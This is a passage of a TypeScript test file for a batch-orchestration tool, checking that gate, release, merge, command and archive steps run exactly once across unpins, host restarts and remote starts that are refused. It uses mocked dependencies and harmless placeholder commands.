            expect(lastPhase(t)).toBe('owed')
            masterGone(t, how, false)
            await t.look()
          },
          expect: { runs: ['gate', 'release'], done: 1 }
        })
      )
    ),
    // R22-S1: the completion check under way when he unpins the master: it stops after that wait.
    ...ALL_HOLDERS.map(
      (h): Cell => ({
        id: `M-E36${SFX[h]}`,
        name: 'archive mode, the completion check under way (a thread here being archived) when he unpins the master: no done saved, no report; pinned again, done once',
        holder: h,
        opts: { then: 'archive-children' },
        run: async (t) => {
          await t.end(() => t.set({ status: 'running' }))
          const setArchived = t.w.registry.setArchived!
          let release: (() => void) | undefined
          t.w.registry.setArchived = async (id, on) => {
            if (id === 'a' && !release) await new Promise<void>((r) => (release = r))
            return setArchived(id, on)
          }
          t.set({ status: 'idle' })
          void t.b.review('m')
          await until(() => release !== undefined)
          masterGone(t, 'unpinned', true)
          release!()
          await settle()
          expect(t.done()).toBe(0)
          expect(lastPhase(t)).toBe('owed')
          masterGone(t, 'unpinned', false)
          await t.look()
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      })
    )
  ]
  /** The round-23 cells (B-end-matrix.md "Round 23"). */
  /** a gate this cell holds until `open`, then the world's own; and the box's version the release waits on */
  const R23 = { w: null as Rig['w'] | null, gate: null as Promise<void> | null, gating: false, status: null as Promise<DeployStatus> | null }
  const ROUND23: Cell[] = [
    // R9-S2: the gate under way when he unpins the master: the release does not start; a fresh pin resumes the run.
    ...ALL_HOLDERS.map(
      (h): Cell => ({
        id: `M-B15${SFX[h]}`,
        name: 'the gate under way when he unpins the master, the gate then green: the release does not start and stays owed; pinned again, the run resumes, the release once, done once',
        holder: h,
        opts: {
          deps: {
            runGate: async (o: GateRunOptions) => {
              if (o.step === 'gate' && R23.gate) {
                R23.gating = true
                await R23.gate
              }
              return R23.w!.runGate(o)
            }
          } as Partial<BatchesDeps>
        },
        run: async (t) => {
          R23.w = t.w
          R23.gating = false
          let open!: () => void
          R23.gate = new Promise<void>((r) => (open = r))
          t.b.landed(t.w.landed('a'))
          void t.b.review('m')
          await until(() => R23.gating)
          masterGone(t, 'unpinned', true)
          open()
          await settle()
          expect(t.runs()).toEqual(['gate'])
          expect(lastPhase(t)).toBe('steps')
          R23.gate = null
          masterGone(t, 'unpinned', false)
          await t.look()
        },
        expect: { runs: ['gate', 'gate', 'release'], done: 1 }
      })
    ),
    // R9-S2: the release waiting for the box's version (after its waits, where it takes effect) when he unpins the master.
    ...ALL_HOLDERS.map(
      (h): Cell => ({
        id: `M-B16${SFX[h]}`,
        name: 'the release waiting for the box\'s version when he unpins the master: it does not take its turn and stays owed; pinned again, the run resumes, the release once, done once',
        holder: h,
        opts: { deployStatus: () => R23.status! },
        run: async (t) => {
          let answer!: (s: DeployStatus) => void
          R23.status = new Promise((resolve) => (answer = resolve))
          t.b.landed(t.w.landed('a'))
          void t.b.review('m')
          const tagging = (v: string): boolean => (JSON.parse(v) as { steps: { id: string; detail?: string }[] }).steps.some((x) => x.id === 'release' && x.detail === 'tagging')
          await until(() => t.writes.some(tagging))
          masterGone(t, 'unpinned', true)
          answer({ phase: 'idle', exit: null, target: null, version: '1.0.1' } as unknown as DeployStatus)
          await settle()
          expect(t.runs()).toEqual(['gate'])
          expect(lastPhase(t)).toBe('steps')
          masterGone(t, 'unpinned', false)
          await t.look()
        },
        expect: { runs: ['gate', 'gate', 'release'], done: 1 }
      })
    )
  ]
  /** The round-24 cells (B-end-matrix.md "Round 24"). */
  /** the branch read after the release, held while `hold` stands (the publish's and the deploy's read) */
  const R24 = { w: null as Rig['w'] | null, hold: null as Promise<void> | null, reading: false }
  const heldRead = async (): Promise<string> => {
    if (R24.hold && R24.w?.runs.some((r) => r.step === 'release')) {
      R24.reading = true
      await R24.hold
    }
    return 'c0ffee0000000000000000000000000000000000'
  }
  const ROUND24: Cell[] = [
    // R10-S2: a held merge waiting its turn in line when he unpins the master: it does not merge, and stays held.
    ...(['L', 'C', 'O'] as const).map((h): Cell => {
      const q = new GateQueue()
      const farMerged: string[] = []
      return {
        id: `M-C5${h === 'L' ? '' : h.toLowerCase()}`,
        name: 'all-at-once, a held merge waiting its turn in line when he unpins the master: it does not merge and stays held; pinned again, the end runs from Land and merges it once',
        holder: h,
        // As the real one: the master read at the first write (R14-S1).
        opts: { land: 'all-at-once', deps: { queue: q, mergeFromOrigin: async (_cwd: string, branch: string, _t: string, _p: boolean, _e?: string, _s?: AbortSignal, live?: () => void) => (live?.(), farMerged.push(branch), { sha: 'beef000000000000000000000000000000000000', merged: true, pushed: true }) } as Partial<BatchesDeps> },
        run: async (t) => {
          farMerged.length = 0
          const merged = (): string[] => (h === 'L' ? t.w.merges.map((m) => m.branch) : [...farMerged])
          // Another run holds the line the held merge waits in: its own checkout's (here), else the project's.
          let free!: () => void
          void onLine(q, h === 'L' ? '/wt-a' : '/repo', 'another batch', () => new Promise<void>((r) => (free = r)))
          holdFrom(t, h)
          void t.b.review('m')
          const branch = h === 'L' ? 'a-follow' : 'far-follow'
          await until(() => q.labels.includes(`land ${branch}`))
          masterGone(t, 'unpinned', true)
          free()
          await settle()
          expect(merged()).toEqual([])
          expect(t.b.get('m').held).toEqual([h === 'L' ? 'a' : `${MACID}:x1`])
          masterGone(t, 'unpinned', false)
          await t.look()
          expect(merged()).toEqual([branch])
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    }),
    // R10-S2: Publish and Deploy after the release, their branch read held when he unpins the master.
    ...ALL_HOLDERS.flatMap((h) =>
      (['publish', 'deploy'] as const).map(
        (act): Cell => ({
          id: `M-B${act === 'publish' ? 18 : 19}${SFX[h]}`,
          name: `${act === 'publish' ? 'Publish' : 'Deploy'} after the release, its branch read held when he unpins the master: not ${act === 'publish' ? 'asked for' : 'requested'} and owed; pinned again, once`,
          holder: h,
          opts: { steps: [S.land, S.gate, S.release, act === 'publish' ? S.publish : S.deploy], deps: { revParse: heldRead } as Partial<BatchesDeps> },
            run: async (t) => {
            R24.w = t.w
            R24.reading = false
            let open!: () => void
            R24.hold = new Promise<void>((r) => (open = r))
            const sent = (): number => (act === 'publish' ? t.w.publish.calls.length : t.w.deploy.requested.length)
            t.b.landed(t.w.landed('a'))
            void t.b.review('m')
            await until(() => R24.reading)
            masterGone(t, 'unpinned', true)
            open()
            await settle()
            expect(sent()).toBe(0)
            R24.hold = null
            masterGone(t, 'unpinned', false)
            // A publish then waits for the feed, which this rig never serves: the review is not awaited.
            void t.b.review('m')
            await until(() => sent() === 1).catch(() => {})
            await settle()
            expect(sent()).toBe(1)
          },
          expect: { runs: ['gate', 'release'], done: 0 }
        })
      )
    )
  ]
  /** The round-25 cells (B-end-matrix.md "Round 25"). */
  /** The round-27 cells (B-end-matrix.md "Round 27"): one act, one check, at its start; owed commands kept on disk. */
  const R27 = { w: null as Rig['w'] | null, syncs: 0, gate: null as Promise<void> | null, gating: false, hangOne: false, endOne: () => {} }
  /** two each-landing commands, `ran` in order; `one` hangs while R27.hangOne */
  const owedCommands = (q: GateQueue, ran: string[]): RigOpts => ({
    steps: [S.land, S.gate, S.release, shell('one', 'one', { when: 'each-landing' }), shell('two', 'two', { when: 'each-landing' })],
    deps: { queue: q, shell: (cmd: string) => (ran.push(cmd), { done: cmd === 'one' && R27.hangOne ? new Promise<{ code: number; signal: null }>((r) => (R27.endOne = () => r({ code: 0, signal: null }))) : Promise.resolve({ code: 0, signal: null }), stop: () => {} }) } as Partial<BatchesDeps>
  })
  /** another run holds a repo's line (the commands' own by default, else the project's `/repo`) until the answer is called */
  const holdLine = (q: GateQueue, cwd = tmpdir()): (() => void) => {
    let free!: () => void
    void onLine(q, cwd, 'another batch', () => new Promise<void>((r) => (free = r)))
    return () => free()
  }
  /** a landing's commands owed to the pin: queued, he unpins, their turn comes */
  const oweCommands = async (t: Rig, q: GateQueue): Promise<void> => {
    const free = holdLine(q)
    t.b.landed(t.w.landed('a'))
    await until(() => q.labels.some((l) => l.startsWith('One')))
    masterGone(t, 'unpinned', true)
    free()
    await settle()
  }
  type OwedRow = { steps: { id: string; status: string }[]; landingDebts?: { commands: string[] }[] }
  /** every landing's commands still owed on a saved row, in order */
  const owedOf = (r: unknown): string[] => ((r as OwedRow).landingDebts ?? []).flatMap((d) => d.commands)
  const ROUND27: Cell[] = [
    // R12-S3: the origin sync is an act: read at its start, after its wait for the repo.
    ...(['C', 'O'] as const).map((h): Cell => {
      const q = new GateQueue()
      return {
        id: `M-B22${SFX[h]}`,
        name: 'the origin sync waits for the repo when he unpins the master: it does not start; pinned again, one sync, then gate, release, done once',
        holder: h,
        opts: { deps: { queue: q, fetchFastForward: async () => (R27.syncs++, { sha: 'x', merged: false, pushed: false }) } as Partial<BatchesDeps> },
        run: async (t) => {
          R27.syncs = 0
          const free = holdLine(q, '/repo')
          t.b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far', target: 'master', subjects: ['x1: far'], sha: 'beef000000000000000000000000000000000000' })
          t.b.landed(t.w.landed('a'))
          void t.b.review('m')
          await until(() => q.labels.some((l) => l.startsWith('origin')))
          masterGone(t, 'unpinned', true)
          free()
          await settle()
          expect(R27.syncs).toBe(0)
          expect(t.runs()).toEqual([])
          masterGone(t, 'unpinned', false)
          await t.look()
          await until(() => t.done() === 1).catch(() => {})
          expect(R27.syncs).toBe(1)
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    }),
    // R12-S4: batch_gate's gate and release go through the one check: a green early gate across an unpin releases nothing.
    ...ALL_HOLDERS.map(
      (h): Cell => ({
        id: `M-B23${SFX[h]}`,
        name: 'an early batch_gate: its gate green after he unpins the master: the release does not start and stays owed; pinned again, the end gates and releases once, done once',
        holder: h,
        opts: {
          deps: {
            runGate: async (o: GateRunOptions) => {
              if (o.step === 'gate' && R27.gate) {
                R27.gating = true
                await R27.gate
              }
              return R27.w!.runGate(o)
            }
          } as Partial<BatchesDeps>
        },
        run: async (t) => {
          R27.w = t.w
          R27.gating = false
          let open!: () => void
          R27.gate = new Promise<void>((r) => (open = r))
          // Early: its holder still at work, one thread landed.
          t.set({ status: 'running' })
          t.b.landed(t.w.landed('a'))
          await settle()
          await t.b.gate(t.w.sessions.get('m')!, {})
          await until(() => R27.gating)
          masterGone(t, 'unpinned', true)
          open()
          await settle()
          expect(t.runs()).toEqual(['gate'])
          R27.gate = null
          masterGone(t, 'unpinned', false)
          t.set({ status: 'idle' })
          await t.look()
          await until(() => t.done() === 1).catch(() => {})
        },
        expect: { runs: ['gate', 'gate', 'release'], done: 1 }
      })
    ),
    // R12-S5: a restart while the pinned-again replay waits in line: both commands still owed, each runs once.
    ...ALL_HOLDERS.map((h): Cell => {
      const q = new GateQueue()
      const ran: string[] = []
      return {
        id: `M-B24${SFX[h]}`,
        name: 'two each-landing commands owed to the pin, the replay queued when the host restarts: both stay owed on disk; after the boot each runs once',
        holder: h,
        opts: owedCommands(q, ran),
        run: async (t) => {
          ran.length = 0
          R27.hangOne = false
          await oweCommands(t, q)
          // Pinned again while the repo is busy: the replay waits in line, and the host restarts there.
          const free = holdLine(q)
          masterGone(t, 'unpinned', false)
          void t.b.review('m')
          await until(() => q.labels.filter((l) => l.startsWith('One')).length > 0)
          await t.bootFrom((r) => owedOf(r).length === 2 && step(r, 'one') === 'running')
          free()
          await t.look()
          await until(() => t.done() === 1).catch(() => {})
          expect(ran).toEqual(['one', 'two'])
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    }),
    // R12-S5: a cut after the first command began, the second still owed: the first is lost (told), the second runs once.
    ...ALL_HOLDERS.map((h): Cell => {
      const q = new GateQueue()
      const ran: string[] = []
      return {
        id: `M-B25${SFX[h]}`,
        name: 'two each-landing commands owed to the pin, cut after the first began: the first is not run again; the second, still owed on disk, runs once after the boot',
        holder: h,
        opts: owedCommands(q, ran),
        run: async (t) => {
          ran.length = 0
          await oweCommands(t, q)
          R27.hangOne = true
          masterGone(t, 'unpinned', false)
          void t.b.review('m')
          await until(() => ran.includes('one'))
          R27.hangOne = false
          await t.bootFrom((r) => owedOf(r).join() === 'two' && step(r, 'one') === 'running')
          // The cut process's command ends with it, and so does its place in the shared line.
          R27.endOne()
          await t.look()
          await until(() => t.done() === 1).catch(() => {})
          expect(ran).toEqual(['one', 'two'])
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    })
  ]
  /** The round-29 cells (B-end-matrix.md "Round 29"). */
  const ROUND29: Cell[] = [
    // R13-S3: a restart on the first queue wait: both commands are on disk with the landing, and run once after the boot.
    ...ALL_HOLDERS.map((h): Cell => {
      const q = new GateQueue()
      const ran: string[] = []
      return {
        id: `M-B26${SFX[h]}`,
        name: 'two each-landing commands waiting in line for their first turn when the host restarts: both are owed on disk with the landing; after the boot each runs once',
        holder: h,
        opts: owedCommands(q, ran),
        run: async (t) => {
          ran.length = 0
          R27.hangOne = false
          const free = holdLine(q)
          t.b.landed(t.w.landed('a'))
          await until(() => q.labels.some((l) => l.startsWith('One')))
          await t.bootFrom((r) => owedOf(r).length === 2 && step(r, 'one') === 'running')
          free()
          await t.look()
          await until(() => t.done() === 1).catch(() => {})
          expect(ran).toEqual(['one', 'two'])
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    })
  ]
  /** The round-30 cells (B-end-matrix.md "Round 30"). */
  const R30 = { fetch: null as Promise<void> | null, fetching: false }
  /** one each-landing command, `ran` in order; `one` hangs while R27.hangOne */
  const oneCommand = (q: GateQueue, ran: string[]): RigOpts => ({
    steps: [S.land, S.gate, S.release, shell('one', 'one', { when: 'each-landing' })],
    deps: { queue: q, shell: (cmd: string) => (ran.push(cmd), { done: cmd === 'one' && R27.hangOne ? new Promise<{ code: number; signal: null }>((r) => (R27.endOne = () => r({ code: 0, signal: null }))) : Promise.resolve({ code: 0, signal: null }), stop: () => {} }) } as Partial<BatchesDeps>
  })
  const detailOf = (row: unknown, id: string): string | undefined => (row as { steps: { id: string; detail?: string }[] }).steps.find((x) => x.id === id)?.detail
  const ROUND30: Cell[] = [
    // R14-S1: the merge's one check at its first write: an unpin during the far fetch moves nothing.
    ...(['C', 'O'] as const).map((h): Cell => {
      const merged: string[] = []
      return {
        id: `M-C7${h.toLowerCase()}`,
        name: 'a far held merge whose fetch is slow when he unpins the master: read at its first write, nothing moves and the hold stays; pinned again, merged once',
        holder: h,
        opts: {
          land: 'all-at-once',
          deps: {
            // As the real one: the fetch, then the master read at the first write (the move).
            mergeFromOrigin: async (_cwd: string, branch: string, _t: string, _p: boolean, _e?: string, _s?: AbortSignal, live?: () => void) => {
              if (R30.fetch) {
                R30.fetching = true
                await R30.fetch
              }
              live?.()
              merged.push(branch)
              return { sha: 'beef000000000000000000000000000000000000', merged: true, pushed: true }
            }
          } as unknown as Partial<BatchesDeps>
        },
        run: async (t) => {
          merged.length = 0
          R30.fetching = false
          let open!: () => void
          R30.fetch = new Promise<void>((r) => (open = r))
          holdFrom(t, h)
          void t.b.review('m')
          await until(() => R30.fetching)
          masterGone(t, 'unpinned', true)
          open()
          await settle()
          expect(merged).toEqual([])
          expect(t.b.get('m').held).toEqual([`${MACID}:x1`])
          R30.fetch = null
          masterGone(t, 'unpinned', false)
          await t.look()
          await until(() => t.done() === 1).catch(() => {})
          expect(merged).toEqual(['far-follow'])
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    }),
    // R14-S2: two landings, one command: the second lands while the first's command runs. Each landing's own debt, run once.
    ...ALL_HOLDERS.map((h): Cell => {
      const q = new GateQueue()
      const ran: string[] = []
      return {
        id: `M-B27${SFX[h]}`,
        name: 'two landings with the same each-landing command, the second landing while the first runs it: the command runs once per landing, and the end waits for both',
        holder: h,
        opts: oneCommand(q, ran),
        run: async (t) => {
          ran.length = 0
          R27.hangOne = true
          t.b.landed(t.w.landed('a'))
          await until(() => ran.length === 1)
          // Another run takes the line next, so the second landing's command still waits when the first ends.
          const free = holdLine(q)
          t.b.landed(t.w.landed('a'))
          await settle()
          R27.hangOne = false
          R27.endOne()
          await settle()
          // The second landing's run still waits in line: the end waits with it.
          expect(t.runs()).toEqual([])
          free()
          await until(() => t.done() === 1).catch(() => {})
          await settle()
          expect(ran).toEqual(['one', 'one'])
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    }),
    // R14-S2: both landings queued before the command's first turn, the host cut while the first runs it.
    ...ALL_HOLDERS.map((h): Cell => {
      const q = new GateQueue()
      const ran: string[] = []
      return {
        id: `M-B28${SFX[h]}`,
        name: 'two landings with the same each-landing command, both waiting in line, the host cut while the first runs it: the first is lost and told; the second, still owed, runs once',
        holder: h,
        opts: oneCommand(q, ran),
        run: async (t) => {
          ran.length = 0
          R27.hangOne = true
          const free = holdLine(q)
          t.b.landed(t.w.landed('a'))
          t.b.landed(t.w.landed('a'))
          await until(() => q.labels.some((l) => l.startsWith('One')))
          free()
          await until(() => ran.length === 1)
          await t.bootFrom((r) => detailOf(r, 'one') === 'running')
          R27.hangOne = false
          R27.endOne()
          await t.look()
          await until(() => t.done() === 1).catch(() => {})
          expect(ran).toEqual(['one', 'one'])
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    })
  ]
  /** The round-31 cells (B-end-matrix.md "Round 31"). */
  const R31 = { w: null as Rig['w'] | null, gate: null as Promise<void> | null, gating: false }
  const heldEach: RigOpts = { land: 'all-at-once', steps: [S.land, shell('one', 'one', { when: 'each-landing' }), S.gate, S.release] }
  const ROUND31: Cell[] = [
    // R15-S2: the end's own merges earn their each-landing commands: one run per merge, before the gate.
    {
      id: 'M-C8c',
      name: 'all-at-once with an each-landing command, two held branches (one here, one from origin): the end merges both, runs the command once per merge, then the gate and the release',
      holder: 'C',
      opts: heldEach,
      run: async (t) => {
        holdFrom(t, 'L')
        holdFrom(t, 'C')
        void t.b.review('m')
        await until(() => t.done() === 1).catch(() => {})
        expect(t.trace()).toEqual(['one', 'one', 'gate', 'release'])
      },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    {
      id: 'M-C9c',
      name: 'the same, the host cut once both merges are on disk with their commands: after the boot the command runs once per merge, then the gate and the release',
      holder: 'C',
      opts: heldEach,
      run: async (t) => {
        holdFrom(t, 'L')
        holdFrom(t, 'C')
        void t.b.review('m')
        await until(() => t.done() === 1).catch(() => {})
        await t.bootFrom((r) => owedOf(r).length === 2)
        await t.look()
        await until(() => t.done() === 1).catch(() => {})
        expect(t.trace()).toEqual(['one', 'one', 'gate', 'release'])
      },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    // R15-S3: a far start this host sent, its answer outstanding, while the gate runs: the release does not start.
    {
      id: 'M-B29c',
      name: 'a far start the master sent while the gate runs, its answer outstanding: the release does not start; refused, the run goes on: gate again, release once, done once',
      holder: 'C',
      opts: {
        deps: {
          runGate: async (o: GateRunOptions) => {
            if (o.step === 'gate' && R31.gate) {
              R31.gating = true
              await R31.gate
            }
            return R31.w!.runGate(o)
          }
        } as Partial<BatchesDeps>
      },
      run: async (t) => {
        R31.w = t.w
        R31.gating = false
        let open!: () => void
        R31.gate = new Promise<void>((r) => (open = r))
        t.b.landed(t.w.landed('a'))
        void t.b.review('m')
        await until(() => R31.gating)
        // The master starts a thread on the box; its answer has not come.
        t.remote.records.push(far('y2', { status: 'running', pending: true }))
        open()
        await settle()
        expect(t.runs()).toEqual(['gate'])
        // The box refuses it: the pending child goes, and the run goes on.
        R31.gate = null
        t.remote.records.splice(t.remote.records.findIndex((r) => r.sessionId === 'y2'), 1)
        await t.look()
        await until(() => t.done() === 1).catch(() => {})
      },
      expect: { runs: ['gate', 'gate', 'release'], done: 1 }
    }
  ]
  /** The round-33 cells (B-end-matrix.md "Round 33"). */
  const R33 = { w: null as Rig['w'] | null, gate: null as Promise<void> | null, gating: false }
  const heldGate = (): Partial<BatchesDeps> =>
    ({
      runGate: async (o: GateRunOptions) => {
        if (o.step === 'gate' && R33.gate) {
          R33.gating = true
          await R33.gate
        }
        return R33.w!.runGate(o)
      }
    }) as Partial<BatchesDeps>
  /** the master's own far start, its answer out, while the gate runs; the review its admission wakes, under the end's guard */
  const pendingDuringGate = async (t: Rig): Promise<void> => {
    R33.w = t.w
    R33.gating = false
    let open!: () => void
    R33.gate = new Promise<void>((r) => (open = r))
    t.b.landed(t.w.landed('a'))
    void t.b.review('m')
    await until(() => R33.gating)
    t.remote.records.push(far('y2', { status: 'running', pending: true }))
    void t.b.review('m')
    await settle()
    R33.gate = null
    open()
    await settle()
  }
  const ROUND33: Cell[] = [
    // R16-S1: an accepted command, then the master's own far start pending during the gate, then refused.
    {
      id: 'M-B30c',
      name: 'a command passed, the master\'s far start pending while the gate runs, then refused: the run goes on from its cursor; the command once, the release once, done once',
      holder: 'C',
      opts: { steps: [S.land, shell('post', 'echo post'), S.gate, S.release], deps: heldGate() },
      run: async (t) => {
        await pendingDuringGate(t)
        expect(t.runs()).toEqual(['gate'])
        // The far host refuses it: the pending child goes, and its wake is the review.
        t.remote.records.splice(t.remote.records.findIndex((r) => r.sessionId === 'y2'), 1)
        void t.b.review('m')
        await until(() => t.done() === 1).catch(() => {})
        expect(t.shells.filter((c) => c === 'echo post')).toHaveLength(1)
      },
      expect: { runs: ['gate', 'gate', 'release'], done: 1 }
    },
    // R16-S1: the same start confirmed: a real join opens a new cycle once it is done.
    {
      id: 'M-B31c',
      name: 'the same far start confirmed: the child joins and opens the next cycle; once it is done the end runs again, the command with it, done once',
      holder: 'C',
      opts: { steps: [S.land, shell('post', 'echo post'), S.gate, S.release], deps: heldGate() },
      run: async (t) => {
        await pendingDuringGate(t)
        const y2 = t.remote.records.find((r) => r.sessionId === 'y2')!
        delete y2.pending
        void t.b.review('m')
        await settle()
        expect(t.done()).toBe(0)
        y2.status = 'idle'
        await t.look()
        await until(() => t.done() === 1).catch(() => {})
        expect(t.shells.filter((c) => c === 'echo post')).toHaveLength(2)
      },
      expect: { runs: ['gate', 'gate', 'release'], done: 1 }
    },
    // R33-S1: two held merges' lists; the host cut while the first command runs; no review asked after the boot.
    (() => {
      const q = new GateQueue()
      const ran: string[] = []
      return {
        id: 'M-C10c',
        name: 'two held merges with an each-landing command, the host cut while the first runs it: its loss told once; the second runs once; then gate, release, done once, with no review asked',
        holder: 'C',
        opts: { ...oneCommand(q, ran), land: 'all-at-once' },
        run: async (t) => {
          ran.length = 0
          R27.hangOne = true
          holdFrom(t, 'L')
          holdFrom(t, 'C')
          void t.b.review('m')
          await until(() => ran.length === 1)
          await t.bootFrom((r) => detailOf(r, 'one') === 'running' && owedOf(r).length === 1)
          R27.hangOne = false
          R27.endOne()
          await until(() => t.done() === 1).catch(() => {})
          expect(ran).toEqual(['one', 'one'])
          expect(t.failed('was running when this host restarted')).toBe(1)
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      } as Cell
    })(),
    // R33-S2: a land-only end, its command queued, the host cut: no archive and no done before the command.
    (() => {
      const q = new GateQueue()
      const ran: string[] = []
      return {
        id: 'M-C11c',
        name: 'a land-only end that archives its children, a held merge\'s command queued when the host restarts: nothing archived and no done until the command has run; then done once',
        holder: 'C',
        opts: { land: 'all-at-once', then: 'archive-children', steps: [S.land, shell('one', 'one', { when: 'each-landing' })], deps: oneCommand(q, ran).deps },
        run: async (t) => {
          ran.length = 0
          const free = holdLine(q)
          holdFrom(t, 'C')
          void t.b.review('m')
          await until(() => q.labels.some((l) => l.startsWith('One')))
          await t.bootFrom((r) => owedOf(r).length === 1 && (r as { phase?: { at: string } }).phase?.at === 'owed' && step(r, 'one') === 'running')
          R27.hangOne = true
          free()
          await until(() => ran.length === 1).catch(() => {})
          expect(t.done()).toBe(0)
          expect(t.remote.acts.filter((a) => a.action === 'archive')).toEqual([])
          R27.hangOne = false
          R27.endOne()
          await until(() => t.done() === 1).catch(() => {})
          expect(ran).toEqual(['one'])
        },
        expect: { runs: [], done: 1 }
      } as Cell
    })()
  ]
  /** The round-35 cells (B-end-matrix.md "Round 35"): the master's far start answered `starting` (the record the real
   *  reply leaves: no longer pending, its status `starting`) while the gate runs, with the review its answer wakes. */
  const startingDuringGate = async (t: Rig): Promise<void> => {
    R33.w = t.w
    R33.gating = false
    let open!: () => void
    R33.gate = new Promise<void>((r) => (open = r))
    t.b.landed(t.w.landed('a'))
    void t.b.review('m')
    await until(() => R33.gating)
    t.remote.records.push(far('y2', { status: 'starting', placing: true }))
    void t.b.review('m')
    await settle()
    R33.gate = null
    open()
    await settle()
  }
  /** Its host refused it in placement: the next read of that host drops it and wakes the batch, as crossHostAgents.ts
   *  does on the refusal it reads (`refusedThere`, whose `batchChanged` schedules a review). */
  const refusedAtNextRead = (t: Rig): void => {
    t.remote.onRefresh = () => {
      t.remote.records.splice(t.remote.records.findIndex((r) => r.sessionId === 'y2'), 1)
      t.remote.onRefresh = null
      t.b.schedule('m')
    }
  }
  const ROUND35: Cell[] = [
    // B R34-S1: the refusal read by the host watch, with no settle or reconnect to wake the batch.
    {
      id: 'M-B32c',
      name: "a command passed, the master's far start answered starting while the gate runs, then refused in placement: the host watch reads it with no other wake; the run goes on from its cursor; the command once, the release once, done once",
      holder: 'C',
      opts: { steps: [S.land, shell('post', 'echo post'), S.gate, S.release], deps: heldGate() },
      run: async (t) => {
        await startingDuringGate(t)
        expect(t.runs()).toEqual(['gate'])
        refusedAtNextRead(t)
        expect(t.b.checkHosts()).toContain('m')
        await until(() => t.done() === 1).catch(() => {})
        expect(t.shells.filter((c) => c === 'echo post')).toHaveLength(1)
      },
      expect: { runs: ['gate', 'gate', 'release'], done: 1 }
    },
    // B R34-S1: the same refusal read by an ordinary review of the batch.
    {
      id: 'M-B33c',
      name: "the same start refused in placement, heard by a read of the batch from outside the end: no cycle armed while it was starting; the command once, the release once, done once",
      holder: 'C',
      opts: { steps: [S.land, shell('post', 'echo post'), S.gate, S.release], deps: heldGate() },
      run: async (t) => {
        await startingDuringGate(t)
        refusedAtNextRead(t)
        // A read of the batch from outside the end (the board's, a batch tool's): it hears the refusal and wakes the end.
        await t.remote.refresh('m')
        await until(() => t.done() === 1).catch(() => {})
        expect(t.shells.filter((c) => c === 'echo post')).toHaveLength(1)
      },
      expect: { runs: ['gate', 'gate', 'release'], done: 1 }
    },
    // B R34-S1: the same start placed: it joins, and opens one new cycle once it is done.
    {
      id: 'M-B34c',
      name: 'the same start placed and joined: one new cycle once it is done; the command twice, done once',
      holder: 'C',
      opts: { steps: [S.land, shell('post', 'echo post'), S.gate, S.release], deps: heldGate() },
      run: async (t) => {
        await startingDuringGate(t)
        const y2 = t.remote.records.find((r) => r.sessionId === 'y2')!
        // Placed: its host's read says it works, and placement is over.
        y2.status = 'running'
        delete y2.placing
        void t.b.review('m')
        await settle()
        expect(t.done()).toBe(0)
        y2.status = 'idle'
        await t.look()
        await until(() => t.done() === 1).catch(() => {})
        expect(t.shells.filter((c) => c === 'echo post')).toHaveLength(2)
      },
      expect: { runs: ['gate', 'gate', 'release'], done: 1 }
    }
  ]
  /** The round-37 cells (B-end-matrix.md "Round 37"): the release held while a thread joins. */
  const R37 = { w: null as Rig['w'] | null, hold: null as Promise<void> | null, held: false }
  const heldRelease = (): Partial<BatchesDeps> =>
    ({
      runGate: async (o: GateRunOptions) => {
        if (o.step === 'release' && R37.hold) {
          R37.held = true
          await R37.hold
        }
        return R37.w!.runGate(o)
      }
    }) as Partial<BatchesDeps>
  const ROUND37: Cell[] = [
    // B R35-S1: a clean far thread joins and settles while the last step runs.
    {
      id: 'M-B35c',
      name: 'a short far thread joins and settles clean while the release runs: the old cycle neither archives it nor says done; the new cycle runs, the command again, and the batch is done once',
      holder: 'C',
      opts: { steps: [S.land, shell('post', 'echo post'), S.release], deps: heldRelease() },
      run: async (t) => {
        R37.w = t.w
        R37.held = false
        let open!: () => void
        R37.hold = new Promise<void>((r) => (open = r))
        t.b.landed(t.w.landed('a'))
        void t.b.review('m')
        await until(() => R37.held)
        t.remote.records.push(far('y2', { status: 'idle' }))
        void t.b.review('m')
        await settle()
        R37.hold = null
        open()
        await until(() => t.shells.filter((c) => c === 'echo post').length === 2 && t.done() >= 1).catch(() => {})
        await settle()
        expect(t.shells.filter((c) => c === 'echo post')).toHaveLength(2)
      },
      expect: { runs: ['release', 'release'], done: 1 }
    },
    // B R35-S1: archive mode; a far start admitted while the completion's first archive waits.
    {
      id: 'M-B36c',
      name: "archive mode: a far start admitted while the completion's first archive waits: no further archive and no done while it is in placement; refused on its host, the host watch's read hears it and the completion goes on, done once",
      holder: 'C',
      opts: { steps: [S.land, S.release], then: 'archive-children', second: true },
      run: async (t) => {
        let open!: () => void
        const hold = new Promise<void>((r) => (open = r))
        let holding = false
        const act = t.remote.act
        t.remote.act = async (m: string, action: string, ids?: readonly string[], o?: { atRest?: boolean }) => {
          if (action === 'archive' && ids?.some((i) => i.endsWith(':x1')) && !holding) {
            holding = true
            await hold
          }
          return act(m, action, ids, o)
        }
        t.b.landed(t.w.landed('a'))
        void t.b.review('m')
        await until(() => holding)
        t.remote.records.push(far('y2', { status: 'starting', placing: true }))
        open()
        await settle()
        expect(t.remote.acts.filter((a) => a.action === 'archive' && a.ids?.some((i) => i.endsWith(':y1')))).toEqual([])
        expect(t.done()).toBe(0)
        // Its host refuses it in placement. Nothing here removes it: the host watch's next read hears the refusal
        // (crossHostAgents.ts `refusedThere` drops it as that read returns).
        t.remote.onRefresh = () => {
          t.remote.records.splice(t.remote.records.findIndex((r) => r.sessionId === 'y2'), 1)
          t.remote.onRefresh = null
        }
        expect(t.b.checkHosts()).toContain('m')
        await until(() => t.done() === 1).catch(() => {})
        expect(t.remote.acts.filter((a) => a.action === 'archive' && a.ids?.some((i) => i.endsWith(':x1')))).toHaveLength(1)
      },
      expect: { runs: ['release'], done: 1 }
    }
  ]
  /** The round-39 cells (B-end-matrix.md "Round 39"): placement as the batch's record says it. */
